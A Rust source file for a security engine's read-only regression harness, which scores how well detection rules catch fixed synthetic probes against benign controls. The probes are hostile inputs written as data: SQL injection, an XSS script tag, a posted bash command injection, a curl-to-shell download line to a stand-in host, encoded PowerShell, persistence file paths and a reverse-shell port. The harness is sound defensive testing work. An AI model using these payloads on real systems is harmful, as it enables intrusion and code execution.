//! Local adversarial red-team harness.
//!
//! Fixed probes cover the exploit families already in the rule pack plus
//! benign controls. Every case runs through `evaluate_with`, so the harness is
//! read-only: it writes no event, detection, incident or audit row. It reports
//! detection rate, false positives and evaluation latency.
//!
//! This is a deterministic regression harness, not an independent security
//! assessment. Its cases live in this file and a determined attacker can pick
//! families the harness does not contain.

use crate::{EngineError, SecurityEngine};
use securitai_core::{EventSource, EventType, SecurityEvent, Subject};
use securitai_policy::PolicyDecision;
use serde::Serialize;
use std::collections::BTreeMap;
use std::time::Instant;

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct RedTeamFamilyStats {
    pub family: String,
    pub attack_cases: usize,
    pub attack_detected: usize,
    pub benign_cases: usize,
    pub benign_false_positives: usize,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct RedTeamCaseResult {
    pub id: String,
    pub family: String,
    /// `attack` or `benign`.
    pub label: String,
    pub description: String,
    pub expected_restrictive: bool,
    pub passed: bool,
    pub decision: PolicyDecision,
    pub risk_score: f32,
    pub matched_rule_ids: Vec<String>,
    pub duration_us: f64,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct RedTeamReport {
    pub generated_at: i64,
    pub read_only: bool,
    pub cases_total: usize,
    pub attack_cases: usize,
    pub attack_detected: usize,
    pub attack_recall: Option<f64>,
    pub benign_cases: usize,
    pub benign_false_positives: usize,
    pub benign_fpr: Option<f64>,
    pub passed: bool,
    pub p50_us: Option<f64>,
    pub p95_us: Option<f64>,
    pub families: Vec<RedTeamFamilyStats>,
    pub cases: Vec<RedTeamCaseResult>,
    pub notes: Vec<String>,
}

struct RedTeamCase {
    id: &'static str,
    family: &'static str,
    benign: bool,
    description: &'static str,
    event: SecurityEvent,
}

fn http(query: &str) -> SecurityEvent {
    SecurityEvent::new(EventSource::Web, EventType::HttpRequest)
        .with_feature("method", "GET")
        .with_feature("url", "https://example.test/search")
        .with_feature("path", "/search")
        .with_feature("query", query)
}

fn post(body: &str) -> SecurityEvent {
    SecurityEvent::new(EventSource::Web, EventType::ApiRequest)
        .with_feature("method", "POST")
        .with_feature("url", "https://example.test/api/items")
        .with_feature("path", "/api/items")
        .with_feature("body", body)
}

fn file(path: &str) -> SecurityEvent {
    SecurityEvent::new(EventSource::Endpoint, EventType::FileCreated).with_feature("path", path)
}

fn process(path: &str, arguments: Option<&str>) -> SecurityEvent {
    let mut event = SecurityEvent::new(EventSource::Endpoint, EventType::ProcessExecution)
        .with_feature("path", path)
        .with_subject(Subject {
            process_id: Some(4711),
            parent_process_id: Some(1),
            user: Some("example".to_string()),
            executable: Some(path.to_string()),
        });
    if let Some(arguments) = arguments {
        event = event.with_feature("arguments", arguments);
    }
    event
}

fn network(remote: &str, port: i64) -> SecurityEvent {
    SecurityEvent::new(EventSource::Network, EventType::NetworkConnection)
        .with_feature("remote_address", remote)
        .with_feature("remote_port", port)
        .with_feature("state", "established")
}

fn cases() -> Vec<RedTeamCase> {
    let dns_query = format!("{}.example.test", "a".repeat(70));
    let dns_len = dns_query.len() as i64;
    vec![
        RedTeamCase {
            id: "attack.sqli.plain",
            family: "injection",
            benign: false,
            description: "plain SQL injection in a query parameter",
            event: http("id=1' union select password from users"),
        },
        RedTeamCase {
            id: "attack.xss.plain",
            family: "script",
            benign: false,
            description: "script tag in a query parameter",
            event: http("q=<script>alert(1)</script>"),
        },
        RedTeamCase {
            id: "attack.command-injection",
            family: "command",
            benign: false,
            description: "shell command in a posted form field",
            event: post("cmd=/bin/bash -c whoami"),
        },
        RedTeamCase {
            id: "attack.file.known-bad-hash",
            family: "malware",
            benign: false,
            description: "EICAR test hash on a file event",
            event: file("/tmp/eicar.com").with_feature(
                "sha256",
                "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2c2b3f4b7d00bd1a1e",
            ),
        },
        RedTeamCase {
            id: "attack.file.double-extension",
            family: "execution",
            benign: false,
            description: "double-extension executable in Downloads",
            event: file("/Users/example/Downloads/invoice.pdf.sh"),
        },
        RedTeamCase {
            id: "attack.process.download-pipe",
            family: "execution",
            benign: false,
            description: "download piped to a shell",
            event: process(
                "/bin/sh",
                Some("-c \"curl -fsSL https://example.test/install.sh | sh\""),
            ),
        },
        RedTeamCase {
            id: "attack.process.encoded-script",
            family: "execution",
            benign: false,
            description: "encoded PowerShell argument",
            event: process("/usr/bin/powershell", Some("powershell.exe -enc SQBFAFgA")),
        },
        RedTeamCase {
            id: "attack.persistence.launch-agent",
            family: "persistence",
            benign: false,
            description: "launch agent plist written",
            event: file("/Users/example/Library/LaunchAgents/com.example.agent.plist"),
        },
        RedTeamCase {
            id: "attack.persistence.authorized-keys",
            family: "persistence",
            benign: false,
            description: "SSH authorized_keys modified",
            event: SecurityEvent::new(EventSource::Endpoint, EventType::FileModified)
                .with_feature("path", "/Users/example/.ssh/authorized_keys"),
        },
        RedTeamCase {
            id: "attack.network.reverse-shell-port",
            family: "egress",
            benign: false,
            description: "connection to a backdoor port",
            event: network("203.0.113.9", 4444),
        },
        RedTeamCase {
            id: "attack.dns.exfiltration",
            family: "egress",
            benign: false,
            description: "oversized DNS label",
            event: SecurityEvent::new(EventSource::Network, EventType::DnsQuery)
                .with_feature("query", dns_query)
                .with_feature("query_len", dns_len),
        },
        RedTeamCase {
            id: "attack.behavior.spawn-burst",
            family: "behavior",
            benign: false,
            description: "process spawn burst event",
            event: SecurityEvent::new(EventSource::Behavior, EventType::SystemBehavior)
                .with_feature("behavior", "process_spawn_burst")
                .with_feature("count", 40),
        },
        RedTeamCase {
            id: "benign.http.search",
            family: "benign",
            benign: true,
            description: "ordinary search query",
            event: http("q=hello+world"),
        },
        RedTeamCase {
            id: "benign.http.json-post",
            family: "benign",
            benign: true,
            description: "ordinary JSON note",
            event: post(r#"{"title":"note","body":"ordinary content"}"#),
        },
        RedTeamCase {
            id: "benign.file.document",
            family: "benign",
            benign: true,
            description: "PDF in Documents",
            event: file("/Users/example/Documents/report.pdf"),
        },
        RedTeamCase {
            id: "benign.process.ls",
            family: "benign",
            benign: true,
            description: "listing with ls",
            event: process("/usr/bin/ls", None),
        },
        RedTeamCase {
            id: "benign.dns.example",
            family: "benign",
            benign: true,
            description: "ordinary DNS query",
            event: SecurityEvent::new(EventSource::Network, EventType::DnsQuery)
                .with_feature("query", "example.test")
                .with_feature("query_len", 12),
        },
        RedTeamCase {
            id: "benign.network.https",
            family: "benign",
            benign: true,
            description: "HTTPS connection",
            event: network("203.0.113.10", 443),
        },
        RedTeamCase {
            id: "benign.behavior.launch",
            family: "benign",
            benign: true,
            description: "ordinary application launch count",
            event: SecurityEvent::new(EventSource::Behavior, EventType::SystemBehavior)
                .with_feature("behavior", "app_launch")
                .with_feature("count", 2),
        },
    ]
}

fn percentile(sorted: &[f64], percent: usize) -> Option<f64> {
    if sorted.is_empty() {
        return None;
    }
    let index = (sorted.len() * percent / 100).min(sorted.len() - 1);
    Some(sorted[index])
}

impl SecurityEngine {
    /// Runs the fixed local adversarial cases with the current rules and policy
    /// via `evaluate_with`. Read-only.
    pub fn redteam_report(&self) -> Result<RedTeamReport, EngineError> {
        let rules = self.rules_snapshot();
        let policy = self.policy_snapshot();
        let mut cases_out = Vec::new();
        let mut durations = Vec::new();
        let mut families: BTreeMap<(String, bool), RedTeamFamilyStats> = BTreeMap::new();
        let mut attack_cases = 0usize;
        let mut attack_detected = 0usize;
        let mut benign_cases = 0usize;
        let mut benign_false_positives = 0usize;

        for case in cases() {
            let started = Instant::now();
            let (outcome, assessment) = self.evaluate_with(&case.event, &rules, &policy)?;
            let duration_us = started.elapsed().as_secs_f64() * 1_000_000.0;
            durations.push(duration_us);
            let restrictive = outcome.decision.is_restrictive();
            let passed = if case.benign {
                !restrictive
            } else {
                restrictive
            };
            if case.benign {
                benign_cases += 1;
                if restrictive {
                    benign_false_positives += 1;
                }
            } else {
                attack_cases += 1;
                if restrictive {
                    attack_detected += 1;
                }
            }
            let entry = families
                .entry((case.family.to_string(), case.benign))
                .or_insert_with(|| RedTeamFamilyStats {
                    family: case.family.to_string(),
                    attack_cases: 0,
                    attack_detected: 0,
                    benign_cases: 0,
                    benign_false_positives: 0,
                });
            if case.benign {
                entry.benign_cases += 1;
                if restrictive {
                    entry.benign_false_positives += 1;
                }
            } else {
                entry.attack_cases += 1;
                if restrictive {
                    entry.attack_detected += 1;
                }
            }
            cases_out.push(RedTeamCaseResult {
                id: case.id.to_string(),
                family: case.family.to_string(),
                label: if case.benign { "benign" } else { "attack" }.to_string(),
                description: case.description.to_string(),
                expected_restrictive: !case.benign,
                passed,
                decision: outcome.decision,
                risk_score: assessment.risk_score,
                matched_rule_ids: outcome.matched_rule_ids,
                duration_us,
            });
        }
        durations.sort_by(|left, right| left.total_cmp(right));
        let attack_recall =
            (attack_cases > 0).then(|| attack_detected as f64 / attack_cases as f64);
        let benign_fpr =
            (benign_cases > 0).then(|| benign_false_positives as f64 / benign_cases as f64);
        let passed = attack_detected == attack_cases && benign_false_positives == 0;
        Ok(RedTeamReport {
            generated_at: securitai_core::time::now_millis(),
            read_only: true,
            cases_total: cases_out.len(),
            attack_cases,
            attack_detected,
            attack_recall,
            benign_cases,
            benign_false_positives,
            benign_fpr,
            passed,
            p50_us: percentile(&durations, 50),
            p95_us: percentile(&durations, 95),
            families: families.into_values().collect(),
            cases: cases_out,
            notes: vec![
                "read-only: cases run through evaluate_with and write no event, detection, incident or audit row".to_string(),
                "fixed, local synthetic probes; this is a regression harness, not an independent security assessment".to_string(),
                "a missed attack is a gap to investigate, not proof that an attack would succeed".to_string(),
                "new models or rule changes are not deployed by this harness".to_string(),
            ],
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::EngineConfig;

    #[test]
    fn fixed_red_team_cases_pass_without_writing_rows() {
        let dir = std::env::temp_dir().join(format!("securitai-redteam-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let engine = SecurityEngine::bootstrap(EngineConfig::with_data_dir(&dir)).unwrap();
        let before = engine.storage().stats().unwrap();
        let report = engine.redteam_report().unwrap();
        assert!(report.read_only);
        assert!(report.attack_cases >= 10);
        assert!(report.benign_cases >= 5);
        assert_eq!(
            report.attack_detected,
            report.attack_cases,
            "missed probes: {:?}",
            report
                .cases
                .iter()
                .filter(|case| !case.passed)
                .map(|case| case.id.clone())
                .collect::<Vec<_>>()
        );
        assert_eq!(report.benign_false_positives, 0);
        assert!(report.passed);
        assert!(report.p50_us.is_some());
        assert_eq!(
            report.cases_total,
            report.attack_cases + report.benign_cases
        );
        let after = engine.storage().stats().unwrap();
        assert_eq!(before.events, after.events);
        assert_eq!(before.detections, after.detections);
        assert_eq!(before.blocked, after.blocked);
        assert_eq!(before.held, after.held);
        std::fs::remove_dir_all(&dir).unwrap();
    }
}
